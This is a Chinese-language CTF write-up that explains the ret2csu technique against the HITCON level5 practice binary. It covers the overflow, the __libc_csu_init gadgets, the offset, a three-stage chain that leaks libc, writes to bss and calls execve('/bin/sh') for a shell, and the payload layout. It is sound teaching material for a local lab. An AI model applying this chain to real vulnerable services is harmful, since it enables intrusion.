# 进阶题 · ret2csu（HITCON level5）

> 题目来源：[ctf-wiki/ctf-challenges · ret2__libc_csu_init/hitcon-level5](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5)
> 教程：[CTF-Wiki · 中级 ROP · ret2csu](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/#ret2csu)
> 纯本地教学用途，不连接任何真实目标。

## 1. 题目与源码

| 文件 | 说明 |
|---|---|
| `level5.c` | 原题源码（题库提供） |
| `level5` | 原版 64 位二进制 |
| `exploit_ret2csu.py` | 我的脚本（gadget 用 capstone 现场定位） |
| `reference/exploit.py` | 题库参考版（依赖 `LibcSearcher`，且 gadget 写死） |

```c
void vulnerable_function() {
    char buf[128];
    read(STDIN_FILENO, buf, 512);     // ← 溢出点：读 512 字节进 128 字节缓冲区
}

int main(int argc, char** argv) {
    write(STDOUT_FILENO, "Hello, World\n", 13);
    vulnerable_function();
}
```

**这题和前四题的三个不同：**

1. **64 位**（前四题都是 32 位）；
2. 程序里**既没有 `system`，也没有 `"/bin/sh"`**；
3. 程序里**没有 `pop rdi; ret` 这种能直接控参的 gadget** —— 这才是这题真正的难点。

## 2. 保护

```
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    No canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
```

无 canary（能溢出）、无 PIE（地址固定）、NX 开（不能写 shellcode）。

## 3. 原理：为什么 64 位比 32 位麻烦

32 位 cdecl **参数走栈**，所以 `ret2libc1` 那种写法——
`[返回地址][假返回地址][参数]`——直接就把参数摆好了。

64 位不一样：**参数走寄存器**（rdi, rsi, rdx, rcx, r8, r9）。
想调用 `write(1, addr, 8)`，就得先把 `rdi=1, rsi=addr, rdx=8` 设好。
而设寄存器只能靠 `pop rdi; ret` 这类 gadget —— 这个小程序里偏偏没有。

**破局点：`__libc_csu_init`。**

这是 gcc 为「调用构造函数」自动生成的函数，**几乎每个动态链接的 ELF 都有**。
它内部有一段循环，恰好能当万能 gadget 用：

```asm
; ---- front：设置参数并调用 ----
400600: mov    rdx, r13          ; 参数 3
400603: mov    rsi, r14          ; 参数 2
400606: mov    edi, r15d         ; 参数 1（注意是 edi，见下方说明）
400609: call   QWORD PTR [r12+rbx*8]   ; 调用 *(r12 + rbx*8)
40060d: add    rbx, 0x1
400611: cmp    rbx, rbp
400614: jne    400600            ; rbx != rbp 就循环
; ---- end：弹出 6 个寄存器 ----
400616: add    rsp, 0x8
40061a: pop    rbx
40061b: pop    rbp
40061c: pop    r12
40061e: pop    r13
400620: pop    r14
400622: pop    r15
400624: ret
```

**它给了我们两件事：**

| gadget | 作用 |
|---|---|
| `0x40061a`（pop×6） | 从栈上一次控制 **rbx, rbp, r12, r13, r14, r15** |
| `0x400600`（mov + call） | 把 **r13→rdx, r14→rsi, r15d→edi**，再 **call [r12+rbx*8]** |

于是：**r12 放"函数地址所在的地址"、rbx=0，就等价于调用那个函数；r13/r14/r15 就是它的三个参数。**

### 两个必须注意的细节

**① rdi 只能控低 32 位。**
`mov edi, r15d` 写的是 32 位寄存器，x86-64 规定**写 32 位寄存器会把高 32 位清零**。
所以 `rdi = r15 的低 32 位`。本例中要传的地址都在 `0x601xxx`（低 4GB 内），完全够用；
但如果目标是高地址（比如 libc 里的 `0x7f...`），这条 gadget 就失效了。

**② 必须让 `rbx + 1 == rbp`，否则死循环。**
`call` 返回后执行 `add rbx,1; cmp rbx,rbp; jne 400600`。
如果不等，它会跳回 `0x400600` 再 `call [r12+rbx*8]` —— 用错地址再调一次，直接崩。
**所以固定 `rbx=0, rbp=1`。**

**③ `call [r12+rbx*8]` 是"间接调用"。**
地址不是 r12 本身，而是 **r12 指向的那 8 个字节**。这就是为什么第三轮我们传 `r12 = bss`：
bss 里存着 `execve` 的地址，`call [bss]` 就等于调 `execve`。

## 4. 偏移 = 136

`buf` 在 `rbp-0x80`，所以：

```
0x80 = 128 字节  缓冲区
+  8 字节        saved rbp
= 136 字节       到了返回地址
```

实测（用 pattern 崩一次，看 RBP 里的 8 字节反查）：

```
RBP 里的 8 字节 = b'haabiaab'
它在 pattern 中的位置 = 128
=> 缓冲区到返回地址的距离 = 136 (0x88)
```

`vulnerable_function` 的结尾是 `leave; ret`，`leave` 会把 `[rbp]` 弹进 RBP——
所以 saved rbp 被覆盖成 pattern，正好拿来定位。

## 5. 利用思路：三轮

因为程序里没有 `system`，也没有 `"/bin/sh"`，所以要**反复回到 main 打三轮**：

| 轮次 | csu 调用 | 目的 |
|---|---|---|
| ① | `write(1, write_got, 8)` | 泄漏 `write` 的真实地址 → 算 libc 基址 → 得到 `execve` |
| ② | `read(0, bss, 16)` | 把 `execve` 地址和 `"/bin/sh"` 写进 bss |
| ③ | `*bss`（即 `execve`），rdi=bss+8 | `execve("/bin/sh", 0, 0)` 拿 shell |

**为什么第一轮能泄漏？** 因为 GOT 表在第一次调用后就被动态链接器填上了真实地址。
`main` 一开始就调过 `write`（打印 "Hello, World"），`read` 也刚用过，所以两个 GOT 项都是真实地址。

**为什么第三轮用 `execve` 而不是 `system`？**
`system` 内部会 fork 一个 `/bin/sh` 并且依赖环境变量（PATH 等），在寄存器可控性有限、
栈布局被打乱的情况下容易失败。`execve("/bin/sh", NULL, NULL)` 直接进内核，只需要三个参数，
更稳。教程作者也是这么处理的。

## 6. payload 结构（一条 csu 链）

```
偏移 0     ┌────────────────────────────┐
           │ 'A' × 136                  │ 填到返回地址
偏移 136   ├────────────────────────────┤
           │ p64(0x40061a)              │ ← 返回地址：pop rbx..r15; ret
偏移 144   │ rbx = 0                    │
偏移 152   │ rbp = 1                    │  pop 这 6 个
偏移 160   │ r12 = 函数地址所在处        │
偏移 168   │ r13 = 参数3 (rdx)          │
偏移 176   │ r14 = 参数2 (rsi)          │
偏移 184   │ r15 = 参数1 (edi)          │
偏移 192   │ p64(0x400600)              │ ← 6 个 pop 之后的 ret 目标
偏移 200   │ 'B' × 0x38 (56 字节)       │ add rsp,8 + 6 次 pop 消耗
偏移 256   │ p64(目标)                  │ ← 最后 ret 到这里（通常是 main）
           └────────────────────────────┘
             共 264 字节，远小于 read 的 512，够用
```

那 56 字节（`0x38`）是怎么来的：

```
add rsp, 8        → 吃掉 8 字节
pop rbx..r15      → 6 × 8 = 48 字节
合计 56
```

## 7. 脚本与运行

```bash
cd answer/05-ret2csu
python3 exploit_ret2csu.py
```

实测输出（libc 基址每次不同）：

```
[+] csu front (mov rdx,r13; ...) = 0x400600
[+] csu end   (pop rbx; ...)     = 0x40061a
[+] write@got = 0x601018  read@got = 0x601020
[+] main = 0x400587  bss = 0x601240
[+] libc = /usr/lib/x86_64-linux-gnu/libc.so.6
[+] write = 0x758000328bd0  →  libc base = 0x758000200000
[+] execve = 0x7580002f7ec0
$ id
uid=1000(roya) ...
```

**关于 libc 版本**：题库还附了当年的 `libc.so.6`，但我们的进程跑的是本机 glibc 2.43，
所以必须用**本机 libc** 的符号偏移（`elf.libc` 会自动通过 `ldd` 找到它）。
用题库那份反而算错。

## 8. 坑

1. **`rbx=0, rbp=1` 不能改**，否则 csu 内部会循环、二次调用错地址。
2. **`r12` 放的是"地址的地址"**，不是函数地址本身。想调 `write` 就放 `write_got`。
3. **`rdi` 只有低 32 位可控**（`mov edi, r15d` 零扩展）。
4. **三轮之间要 `recvuntil(b'Hello, World\n')` 对齐**，因为每轮回 main 都会重新打印。
5. **第二轮 `read(0, bss, 16)` 之后要 `sleep(0.2)` 再发 16 字节**，
   否则这 16 字节可能被上一轮的 `read(0, buf, 512)` 一起吞掉。
6. 参考版用了 `LibcSearcher`（要联网/自带数据库）；我们直接用本机 libc，离线可跑。

## 9. 32 位 vs 64 位（这题是 64 位）

| | 32 位（前四题） | 64 位（本题） |
|---|---|---|
| 返回地址 | 4 字节 `p32` | 8 字节 `p64` |
| 传参 | 全部压栈 | rdi, rsi, rdx, rcx, r8, r9 |
| 找 gadget | `pop eax; ret` 很常见 | 小程序的 `pop rdi` 常常没有 → 用 csu |
| 栈对齐 | 基本不管 | 调 libc 函数前要 16 字节对齐（本题调 `read`/`write`/`execve` 恰好没踩到） |
| 地址含 `\x00` | 少见 | `p64` 高位全 `\x00` → `read` 不受影响，但 `gets`/`strcpy` 会被截断 |

> 本题用 `read` 读入，所以 `\x00` 不是问题；如果是 `gets`，p64 就没法直接用了。

## 10. 一句话总结

**没有 `pop rdi` 怎么办？去 `__libc_csu_init` 里借。** 一段 pop×6、一段 mov+call，
拼起来就是"调任意函数、控三个参数"的万能跳板——这就是 ret2csu。
